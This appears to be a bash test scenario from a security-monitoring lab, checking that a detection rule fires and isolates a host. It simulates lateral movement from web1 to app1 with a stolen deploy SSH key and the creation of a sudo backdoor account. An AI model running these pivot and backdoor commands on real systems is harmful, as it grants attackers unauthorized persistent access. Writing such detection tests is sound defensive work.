#!/usr/bin/env bash
# Scenario 04 — Traversal to another server once in.
#
# The attacker has a foothold on web1. It discovers the deploy private key web1
# uses for app1, pivots over the segment to app1, and creates a sudo backdoor
# account there. The admin change trips account.admin_added (critical) on the
# SECOND server. Expected response on app1: isolate — containment fires on the
# host the attacker moved to, while the monitor keeps the single cross-host
# view (and raises correlation.multi_host if the same indicator recurs).
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck source=/dev/null
source "$HERE/../lib.sh"

echo "[04] lateral traversal web1 -> app1, backdoor admin on app1  ->  account.admin_added  ->  isolate (app1)"
EX="$(snapshot_incidents)"
WIP="$(seg_ip web1)"; PIP="$(seg_ip app1)"
# Unique account each run: a genuinely new admin is an unambiguous delta the
# poll always catches (reusing one fixed name can net out between polls).
BD="backdoor$(date +%s)"

# Pivot script that runs ON web1, using the discovered deploy key to reach app1.
PIVOT="ssh -i /home/appsvc/.ssh/id_ed25519 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=6 appsvc@$PIP 'sudo /usr/bin/env bash -c \"useradd -M $BD; usermod -aG sudo $BD; id $BD\"'"

# Stage the pivot on web1 (stdin chains through both SSH hops), then run it.
printf '%s\n' "$PIVOT" | op_ssh attacker "ssh $ATK_SSH appsvc@$WIP 'cat > /tmp/pivot.sh'" 2>/dev/null || true
op_ssh attacker "ssh $ATK_SSH appsvc@$WIP 'bash /tmp/pivot.sh'" 2>/dev/null || true
echo "  attacker: pivoted web1 -> app1 and added sudo backdoor '$BD' on app1"

assert_rule "traversal/admin_added" account.admin_added isolate "$EX"; R=$?
find_inc correlation.multi_host "$EX" >/dev/null 2>&1 && echo "  [info] correlation.multi_host raised across hosts"
lab_release app1
exit $R
